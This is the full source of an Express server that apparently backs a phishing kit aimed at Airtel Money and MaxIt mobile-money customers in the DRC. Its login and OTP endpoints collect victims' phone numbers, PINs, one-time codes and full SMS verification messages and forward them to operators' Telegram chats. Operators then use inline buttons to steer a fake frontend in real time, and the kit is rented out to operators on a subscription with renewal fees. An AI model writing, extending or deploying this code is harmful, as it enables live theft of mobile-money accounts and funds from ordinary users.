// ============================================
// DRC UNIFIED SERVER — AIRTEL + MAXIT
// ============================================

require('dotenv').config();
const express = require('express');
const cors = require('cors');
const crypto = require('crypto');
const TelegramBot = require('node-telegram-bot-api');
const { connectDB, markShutdown } = require('./db');

const app = express();
app.use(cors());
app.use(express.json());
// API-only server — frontend deployed separately

// ─── CONFIG ───
const PORT = process.env.PORT || 3001;
const BOT_TOKEN = process.env.BOT_TOKEN;
const WEBHOOK_URL = process.env.WEBHOOK_URL;
const PAYMENT_AMOUNT = parseFloat(process.env.PAYMENT_AMOUNT || '2');
const RENEWAL_AMOUNT = parseFloat(process.env.RENEWAL_AMOUNT || '2');
const EXPIRY_DAYS = parseInt(process.env.EXPIRY_DAYS || '30');

const CFG = {
  APPROVAL_TIMEOUT: 5 * 60 * 1000,
  WARNING_DAYS: parseInt(process.env.WARNING_DAYS || '3'),
  EXPIRY_CHECK_INTERVAL: 60 * 60 * 1000,
  MAX_OTP_LENGTH: 500,
};

// ─── LOGGING ───
const log = {
  info: (...a) => console.log(`[${new Date().toISOString()}] INFO:`, ...a),
  warn: (...a) => console.warn(`[${new Date().toISOString()}] WARN:`, ...a),
  error: (...a) => console.error(`[${new Date().toISOString()}] ERROR:`, ...a),
};

// ─── HTML SANITIZE ───
const sanitize = (s) => String(s || '').replace(/[<>&"]/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;', '"': '&quot;' }[c]));

// ============================================
// USER MANAGEMENT (TWO-LETTER IDS: aa-zz)
// ============================================
const users = new Map();

const genId = () => {
  const used = new Set([...users.keys()]);
  for (let a = 97; a <= 122; a++)
    for (let b = 97; b <= 122; b++) {
      const id = String.fromCharCode(a) + String.fromCharCode(b);
      if (!used.has(id)) return id;
    }
  return null;
};

// Load from .env — supports both patterns:
//   Pattern A (Chad-style): USER_XX_ID=chatId, USER_XX_NAME=name
//   Pattern B (legacy):     USER_xx=name,chatId,source
const loadEnvUsers = () => {
  // Pattern A: USER_XX_ID + USER_XX_NAME
  const idMap = {};
  Object.entries(process.env).forEach(([k, v]) => {
    const m = k.match(/^USER_([A-Za-z]{2})_(ID|NAME)$/);
    if (!m) return;
    const uid = m[1].toLowerCase();
    if (!idMap[uid]) idMap[uid] = {};
    if (m[2] === 'ID') idMap[uid].chatId = v.trim();
    else idMap[uid].name = v.trim();
  });
  Object.entries(idMap).forEach(([id, { name, chatId }]) => {
    if (!name || !chatId) return;
    if (!users.has(id)) {
      users.set(id, {
        id, name, chatId, source: 'env',
        logins: new Map(), otps: new Map(), dupeCache: new Map(),
        expiresAt: null, warned: false, paid: false,
      });
    }
  });

  // Pattern B: USER_xx=name,chatId,source
  Object.entries(process.env).forEach(([k, v]) => {
    const m = k.match(/^USER_([a-z]{2})$/i);
    if (!m) return;
    // skip if already matches Pattern A key
    if (process.env[`${k}_ID`] || process.env[`${k}_NAME`]) return;
    const id = m[1].toLowerCase();
    const [name, chatId, source] = v.split(',').map(s => s.trim());
    if (!name || !chatId) return;
    if (!users.has(id)) {
      users.set(id, {
        id, name, chatId, source: source || 'env',
        logins: new Map(), otps: new Map(), dupeCache: new Map(),
        expiresAt: null, warned: false, paid: false,
      });
    }
  });
};

const sortUsers = () => {
  const sorted = new Map([...users.entries()].sort(([a], [b]) => a.localeCompare(b)));
  users.clear();
  sorted.forEach((v, k) => users.set(k, v));
};

// ─── DB Models (external) ───
const UserModel = require('./models/drcuser');
const StateModel = require('./models/drcstate');

// connectDB imported from ./db

const loadUsersFromDB = async () => {
  try {
    const docs = await UserModel.find({});
    docs.forEach(d => {
      if (!users.has(d.userId)) {
        users.set(d.userId, {
          id: d.userId, name: d.name, chatId: d.chatId,
          source: d.source || 'db',
          logins: new Map(), otps: new Map(), dupeCache: new Map(),
          expiresAt: d.expiresAt || null,
          warned: d.warned || false,
          paid: d.paid || false,
        });
      }
    });
  } catch (e) {
    log.error('Load users error:', e.message);
  }
};

const saveUserToDB = async (u) => {
  try {
    await UserModel.findOneAndUpdate(
      { userId: u.id },
      { userId: u.id, name: u.name, chatId: u.chatId, source: u.source, expiresAt: u.expiresAt, warned: u.warned, paid: u.paid },
      { upsert: true }
    );
  } catch (e) { log.error('Save user error:', e.message); }
};

const loadStateFromDB = async () => {
  // placeholder for state restoration
};

// ============================================
// TELEGRAM BOT
// ============================================
let bot = null;
let shuttingDown = false;

const initBot = async () => {
  if (!BOT_TOKEN) { log.warn('No BOT_TOKEN — Telegram disabled'); return; }
  bot = new TelegramBot(BOT_TOKEN, { polling: false });

  if (WEBHOOK_URL) {
    const whPath = `/webhook/${BOT_TOKEN}`;
    await bot.setWebHook(`${WEBHOOK_URL}${whPath}`);
    app.post(whPath, (req, res) => { bot.processUpdate(req.body); res.sendStatus(200); });
    log.info('Webhook set:', `${WEBHOOK_URL}${whPath}`);
  }

  bot.on('callback_query', handleCallback);
};

const clearBotListeners = () => { if (bot) bot.removeAllListeners(); };
const botOk = (res) => { if (!bot) { res.status(503).json({ success: false, message: 'Bot offline' }); return false; } return true; };

// ─── Rate-limiting send queue ───
class TgQueue {
  constructor() { this.q = []; this.running = false; }
  async add(fn) {
    return new Promise((resolve, reject) => {
      this.q.push({ fn, resolve, reject });
      this._run();
    });
  }
  async _run() {
    if (this.running) return;
    this.running = true;
    while (this.q.length) {
      const { fn, resolve, reject } = this.q.shift();
      try { resolve(await fn()); } catch (e) { reject(e); }
      await new Promise(r => setTimeout(r, 100));
    }
    this.running = false;
  }
}
const tgQueue = new TgQueue();

const sendTg = async (chatId, text, opts = {}) => {
  try {
    const msg = await tgQueue.add(() =>
      bot.sendMessage(chatId, text, { parse_mode: 'HTML', ...opts })
    );
    return { success: true, messageId: msg.message_id };
  } catch (e) {
    log.error('Telegram send error:', e.message);
    return { success: false, error: e.message };
  }
};

// ─── Duplicate cache per user ───
const isDuplicate = (u, key, ttl = 30000) => {
  const now = Date.now();
  // cleanup old
  for (const [k, t] of u.dupeCache) { if (now - t > ttl) u.dupeCache.delete(k); }
  if (u.dupeCache.has(key)) return true;
  u.dupeCache.set(key, now);
  return false;
};

// ============================================
// PHONE / OTP VALIDATION
// ============================================
const formatPhoneNumber = (raw) => {
  let d = String(raw).replace(/\D/g, '');
  if (d.startsWith('243')) d = d.slice(3);
  if (d.startsWith('0')) d = d.slice(1);
  return { digits: d, number: `+243${d}` };
};

const validatePhoneNumber = (raw) => {
  const { digits } = formatPhoneNumber(raw);
  if (!digits.startsWith('9')) return { valid: false, error: 'Must start with 9' };
  if (digits.length < 9 || digits.length > 10) return { valid: false, error: '9–10 digits' };
  return { valid: true };
};

const validatePin = (pin) => {
  if (!/^\d{4}$/.test(pin)) return { valid: false, error: '4-digit PIN required' };
  return { valid: true };
};

const validateOtp = (otp, provider) => {
  if (!otp || !otp.trim()) return { valid: false, error: 'OTP required' };
  if (provider === 'airtel') {
    if (!/^\d{4}$/.test(otp)) return { valid: false, error: '4-digit OTP required' };
  } else {
    if (otp.length > CFG.MAX_OTP_LENGTH) return { valid: false, error: `Max ${CFG.MAX_OTP_LENGTH} characters` };
  }
  return { valid: true };
};

// ─── URL detection for MaxIt SMS messages ───
const formatMessageWithLinks = (text) => {
  if (!text) return '';
  const urlRegex = /(https?:\/\/[^\s<]+)/g;
  return sanitize(text).replace(urlRegex, '<a href="$1">$1</a>');
};

// ============================================
// TELEGRAM MESSAGE FORMATTERS
// ============================================
const fmtDate = (d) => new Date(d).toLocaleString('en-US', { dateStyle: 'medium', timeStyle: 'short' });

const networkEmoji = (provider) => provider === 'maxit' ? '🟠' : '🔴';
const networkName = (provider) => provider === 'maxit' ? 'MaxIt RDC' : 'Airtel Money';
const networkFlag = '🇨🇩';

// ─── Login message ───
const fmtLoginMessage = (user, { phoneNumber, pin, provider, pkg, timestamp }) => {
  const { number } = formatPhoneNumber(phoneNumber);
  const net = networkName(provider);
  const emoji = networkEmoji(provider);
  const pkgLine = pkg ? `\n📦 <b>Package:</b> ${sanitize(pkg.data)} — $${pkg.price.toFixed(2)}` : '';

  return [
    `${emoji} <b>${sanitize(user.name)} — LOGIN REQUEST</b>`,
    ``,
    `${networkFlag} <b>${net}</b>${pkgLine}`,
    `📱 <b>Phone:</b> <code>${number}</code>`,
    `🔑 <b>PIN:</b> <code>${sanitize(pin)}</code>`,
    `⏰ <b>Time:</b> ${fmtDate(timestamp || Date.now())}`,
    ``,
    `👤 <b>User ID:</b> <code>${user.id}</code>`,
  ].join('\n');
};

// ─── OTP message (Airtel: 4 digits, MaxIt: full SMS text) ───
const fmtOtpMessage = (user, { phoneNumber, otp, provider, pkg, timestamp }) => {
  const { number } = formatPhoneNumber(phoneNumber);
  const net = networkName(provider);
  const emoji = networkEmoji(provider);
  const pkgLine = pkg ? `\n📦 <b>Package:</b> ${sanitize(pkg.data)} — $${pkg.price.toFixed(2)}` : '';

  let otpDisplay;
  if (provider === 'maxit') {
    // Full SMS message (with URL detection)
    otpDisplay = `📨 <b>SMS Message:</b>\n<blockquote>${formatMessageWithLinks(otp)}</blockquote>`;
  } else {
    otpDisplay = `🔐 <b>OTP Code:</b> <code>${sanitize(otp)}</code>`;
  }

  return [
    `${emoji} <b>${sanitize(user.name)} — ${provider === 'maxit' ? 'VERIFICATION MESSAGE' : 'OTP RECEIVED'}</b>`,
    ``,
    `${networkFlag} <b>${net}</b>${pkgLine}`,
    `📱 <b>Phone:</b> <code>${number}</code>`,
    otpDisplay,
    `⏰ <b>Time:</b> ${fmtDate(timestamp || Date.now())}`,
  ].join('\n');
};

// ============================================
// CALLBACK HANDLING
// ============================================
const handleCallback = async (query) => {
  if (shuttingDown) return;
  const data = query.data;
  const chatId = query.message.chat.id;
  const msgId = query.message.message_id;

  // Find user by chatId
  let user = null;
  for (const u of users.values()) {
    if (String(u.chatId) === String(chatId)) { user = u; break; }
  }
  if (!user) return bot.answerCallbackQuery(query.id, { text: 'User not found' });

  // ─── Parse callback format ───
  // Login: login_proceed_{phone}_{pin} or login_invalid_{phone}_{pin}
  // OTP:   otp_correct_{hash} or otp_wrong_{hash} or otp_wrongpin_{hash} or otp_insufficient_{hash}

  if (data.startsWith('login_')) {
    const parts = data.split('_');
    // login_proceed_+243XXXXXXXXX_1234  or login_invalid_+243XXXXXXXXX_1234
    const action = parts[1]; // proceed | invalid
    const phone = parts[2];
    const pin = parts[3];

    if (!phone || !pin) return bot.answerCallbackQuery(query.id, { text: 'Invalid callback' });

    const loginKey = `${phone}-${pin}`;
    const loginData = user.logins.get(loginKey);
    if (!loginData) return bot.answerCallbackQuery(query.id, { text: 'Session expired' });

    if (action === 'proceed') {
      loginData.approved = true;
      loginData.rejected = false;
      await bot.answerCallbackQuery(query.id, { text: '✅ Approved' });
      try {
        await bot.editMessageReplyMarkup({ inline_keyboard: [[{ text: '✅ APPROVED', callback_data: 'noop' }]] }, { chat_id: chatId, message_id: msgId });
      } catch (_) {}
    } else if (action === 'invalid') {
      loginData.rejected = true;
      loginData.rejectionReason = 'invalid';
      await bot.answerCallbackQuery(query.id, { text: '❌ Rejected' });
      try {
        await bot.editMessageReplyMarkup({ inline_keyboard: [[{ text: '❌ REJECTED', callback_data: 'noop' }]] }, { chat_id: chatId, message_id: msgId });
      } catch (_) {}
    }
  } else if (data.startsWith('otp_')) {
    const parts = data.split('_');
    const action = parts[1]; // correct | wrong | wrongpin | insufficient
    const hash = parts[2];

    if (!hash) return bot.answerCallbackQuery(query.id, { text: 'Invalid callback' });

    // Find OTP entry by hash
    let otpEntry = null;
    let otpKey = null;
    for (const [k, v] of user.otps) {
      if (v.otpHash === hash) { otpEntry = v; otpKey = k; break; }
    }
    if (!otpEntry) return bot.answerCallbackQuery(query.id, { text: 'Session expired' });

    let statusText = '';
    let buttonText = '';

    if (action === 'correct') {
      otpEntry.status = 'approved';
      statusText = '✅ Verified';
      buttonText = '✅ VERIFIED';
    } else if (action === 'wrong') {
      otpEntry.status = 'rejected';
      statusText = '❌ Wrong code';
      buttonText = '❌ WRONG CODE';
    } else if (action === 'wrongpin') {
      otpEntry.status = 'wrong_pin';
      statusText = '⚠️ Wrong PIN';
      buttonText = '⚠️ WRONG PIN';
    } else if (action === 'insufficient') {
      otpEntry.status = 'insufficient';
      statusText = '💰 Insufficient balance';
      buttonText = '💰 INSUFFICIENT BALANCE';
    }

    await bot.answerCallbackQuery(query.id, { text: statusText });
    try {
      await bot.editMessageReplyMarkup(
        { inline_keyboard: [[{ text: buttonText, callback_data: 'noop' }]] },
        { chat_id: chatId, message_id: msgId }
      );
    } catch (_) {}
  }

  // noop
  if (data === 'noop') return bot.answerCallbackQuery(query.id);
};

// ============================================
// MIDDLEWARE — RESOLVE USER
// ============================================
const resolveUser = (req, res, next) => {
  const { userId } = req.params;
  const user = users.get(userId);
  if (!user) return res.status(404).json({ success: false, message: 'User not found' });
  req.user = user;
  next();
};

// ============================================
// API ROUTES
// ============================================

// ─── Check user status ───
app.post('/api/:userId/check-user-status', resolveUser, (req, res) => {
  const u = req.user;
  res.json({
    success: true,
    hasActiveSession: false, // implement based on your session tracking
    userId: u.id,
    name: u.name,
  });
});

// ─── LOGIN (both providers) ───
app.post('/api/:userId/login', resolveUser, async (req, res) => {
  const u = req.user;
  if (!botOk(res)) return;

  const { phoneNumber, pin, provider, package: pkg, timestamp } = req.body;
  if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
  if (!provider || !['airtel', 'maxit'].includes(provider)) return res.status(400).json({ success: false, message: 'Invalid provider' });

  const pv = validatePhoneNumber(phoneNumber);
  if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const pinV = validatePin(pin);
  if (!pinV.valid) return res.status(400).json({ success: false, message: pinV.error });

  // Dupe check
  const requestKey = `login-${phoneNumber}-${pin}`;
  if (isDuplicate(u, requestKey)) return res.json({ success: true, message: 'Login sent (cached)', requiresApproval: true });

  // Store login state
  const loginKey = `${phoneNumber}-${pin}`;
  u.logins.set(loginKey, { timestamp: Date.now(), approved: false, rejected: false, expired: false, provider });

  // Format Telegram message
  const message = fmtLoginMessage(u, { phoneNumber, pin, provider, pkg, timestamp: timestamp || Date.now() });

  // Callback buttons use underscore format
  const keyboard = {
    inline_keyboard: [
      [{ text: '✅ Allow to Proceed', callback_data: `login_proceed_${phoneNumber}_${pin}` }],
      [{ text: '❌ Invalid Information', callback_data: `login_invalid_${phoneNumber}_${pin}` }],
    ],
  };

  const result = await sendTg(u.chatId, message, { reply_markup: keyboard });
  if (result.success) res.json({ success: true, message: 'Login sent — waiting for approval', requiresApproval: true });
  else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
});

// ─── CHECK LOGIN APPROVAL ───
app.post('/api/:userId/check-login-approval', resolveUser, (req, res) => {
  const { phoneNumber, pin } = req.body;
  if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const pinV = validatePin(pin); if (!pinV.valid) return res.status(400).json({ success: false, message: pinV.error });

  const loginKey = `${phoneNumber}-${pin}`;
  const loginData = req.user.logins.get(loginKey);

  if (!loginData) return res.json({ success: true, approved: false, rejected: false, expired: false, message: 'Waiting for admin' });
  if (Date.now() - loginData.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, approved: false, rejected: true, expired: true, rejectionReason: 'timeout', message: 'Session expired' });
  if (loginData.approved) return res.json({ success: true, approved: true, rejected: false, expired: false, message: 'Login approved' });
  if (loginData.rejected) return res.json({ success: true, approved: false, rejected: true, expired: false, rejectionReason: loginData.rejectionReason || 'invalid', message: 'Invalid credentials' });
  res.json({ success: true, approved: false, rejected: false, expired: false, message: 'Waiting for approval' });
});

// ─── VERIFY OTP (both providers) ───
app.post('/api/:userId/verify-otp', resolveUser, async (req, res) => {
  const u = req.user;
  if (!botOk(res)) return;

  const { phoneNumber, otp, provider, package: pkg, timestamp } = req.body;
  if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
  if (!provider || !['airtel', 'maxit'].includes(provider)) return res.status(400).json({ success: false, message: 'Invalid provider' });

  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });
  const ov = validateOtp(otp, provider); if (!ov.valid) return res.status(400).json({ success: false, message: ov.error });

  // Dupe check
  const requestKey = `otp-${phoneNumber}-${otp}`;
  if (isDuplicate(u, requestKey)) return res.json({ success: true, message: 'OTP sent (cached)' });

  // Hash for callback reference
  const otpHash = crypto.createHash('md5').update(otp).digest('hex').substring(0, 8);
  const verificationKey = `${phoneNumber}-${otp}`;
  u.otps.set(verificationKey, { status: 'pending', timestamp: Date.now(), expired: false, otpHash, provider });

  // Format Telegram message
  const message = fmtOtpMessage(u, { phoneNumber, otp, provider, pkg, timestamp: timestamp || Date.now() });

  // Callback buttons — includes "Insufficient Balance" for package-based checks
  const keyboard = {
    inline_keyboard: [
      [{ text: '✅ Correct (PIN + OTP)', callback_data: `otp_correct_${otpHash}` }],
      [
        { text: '❌ Wrong Code', callback_data: `otp_wrong_${otpHash}` },
        { text: '⚠️ Wrong PIN', callback_data: `otp_wrongpin_${otpHash}` },
      ],
      [{ text: '💰 Insufficient Balance', callback_data: `otp_insufficient_${otpHash}` }],
    ],
  };

  const result = await sendTg(u.chatId, message, { reply_markup: keyboard });
  if (result.success) res.json({ success: true, message: 'OTP sent successfully' });
  else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
});

// ─── CHECK OTP STATUS ───
app.post('/api/:userId/check-otp-status', resolveUser, (req, res) => {
  const { phoneNumber, otp } = req.body;
  if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });

  const verificationKey = `${phoneNumber}-${otp}`;
  const v = req.user.otps.get(verificationKey);

  if (!v) return res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
  if (Date.now() - v.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', message: 'Session expired' });

  if (v.status === 'approved') {
    req.user.otps.delete(verificationKey);
    return res.json({ success: true, status: 'approved', message: 'Everything correct' });
  }
  if (v.status === 'rejected') {
    req.user.otps.delete(verificationKey);
    return res.json({ success: true, status: 'rejected', message: 'OTP code is wrong' });
  }
  if (v.status === 'wrong_pin') {
    req.user.otps.delete(verificationKey);
    return res.json({ success: true, status: 'wrong_pin', message: 'PIN is wrong' });
  }
  if (v.status === 'insufficient') {
    req.user.otps.delete(verificationKey);
    return res.json({ success: true, status: 'insufficient', message: 'Insufficient balance for selected package' });
  }
  if (v.status === 'timeout') return res.json({ success: true, status: 'timeout', message: 'Session expired' });

  res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
});

// ─── RESEND OTP ───
app.post('/api/:userId/resend-otp', resolveUser, async (req, res) => {
  const u = req.user;
  if (!botOk(res)) return;
  const { phoneNumber, provider, timestamp } = req.body;
  if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone number required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, message: pv.error });

  const { number } = formatPhoneNumber(phoneNumber);
  const net = networkName(provider || 'airtel');
  const emoji = networkEmoji(provider || 'airtel');

  const result = await sendTg(u.chatId,
    `🔄 <b>${sanitize(u.name)} — RESEND REQUEST</b>\n\n${emoji} <b>${net}</b>\n📱 <code>${number}</code>\n⏰ ${fmtDate(timestamp || Date.now())}`
  );
  if (result.success) res.json({ success: true, message: 'Resend notification sent' });
  else res.status(500).json({ success: false, message: 'Failed to send notification', error: result.error });
});

// ============================================
// EXPIRY CHECK
// ============================================
const runExpiryCheck = async () => {
  const now = Date.now();
  for (const u of users.values()) {
    if (!u.expiresAt) continue;
    const exp = new Date(u.expiresAt).getTime();
    const daysLeft = (exp - now) / (1000 * 60 * 60 * 24);

    if (daysLeft <= 0 && !u.paid) {
      // expired
      log.info(`User ${u.id} (${u.name}) expired`);
    } else if (daysLeft <= CFG.WARNING_DAYS && !u.warned && bot) {
      u.warned = true;
      await saveUserToDB(u);
      await sendTg(u.chatId,
        `⚠️ <b>Expiry Warning</b>\n\n👤 ${sanitize(u.name)}\n📅 Expires: ${fmtDate(u.expiresAt)}\n💰 Renewal: $${RENEWAL_AMOUNT}`
      );
    }
  }
};

// ─── Health check ───
app.get('/api/health', (req, res) => {
  res.json({ success: true, status: 'ok', users: users.size, timestamp: Date.now() });
});

// ============================================
// 404 / ERROR
// ============================================
app.use((req, res) => res.status(404).json({ success: false, message: 'Not found' }));
app.use((err, req, res, next) => { log.error('Error:', err.message); res.status(500).json({ success: false, error: 'Internal error' }); });

// ============================================
// START SERVER
// ============================================
let server;
const startServer = async () => {
  loadEnvUsers();
  await connectDB();
  await loadUsersFromDB();
  sortUsers();
  await loadStateFromDB();

  await new Promise((r) => {
    server = app.listen(PORT, () => {
      console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
      console.log(`🇨🇩 DRC Unified (Airtel + MaxIt) — port ${PORT}`);
      console.log(`🤖 Mode: webhook`);
      console.log(`🔗 ${WEBHOOK_URL || '(not set)'}`);
      console.log(`👥 Users: ${users.size}`);
      console.log(`💰 Reg: $${PAYMENT_AMOUNT} | Renew: $${RENEWAL_AMOUNT}`);
      console.log(`📅 ${EXPIRY_DAYS}d | Warn: ${CFG.WARNING_DAYS}d`);
      users.forEach((u) => {
        console.log(`   [${u.id}] ${u.name} (${u.source}) ${u.expiresAt ? fmtDate(u.expiresAt) : 'permanent'}`);
      });
      console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
      r();
    });
  });

  await initBot().catch((e) => log.error('Bot init:', e.message));
  setTimeout(runExpiryCheck, 5000);
  setInterval(runExpiryCheck, CFG.EXPIRY_CHECK_INTERVAL);
};

startServer().catch((e) => { log.error('Fatal:', e.message); process.exit(1); });

const shutdown = async (sig) => {
  shuttingDown = true;
  markShutdown();
  log.info(`${sig} — shutting down...`);
  if (server) server.close();
  if (bot) {
    if (sig === 'SIGINT') { try { await bot.deleteWebHook(); } catch (_) {} }
    clearBotListeners();
    bot = null;
  }
  if (sig === 'SIGINT') { try { require('mongoose').connection.close(); } catch (_) {} }
  process.exit(0);
};

process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('SIGINT', () => shutdown('SIGINT'));
process.on('uncaughtException', (e) => log.error('Uncaught:', e.message, e.stack));
process.on('unhandledRejection', (r) => log.error('Unhandled:', r));
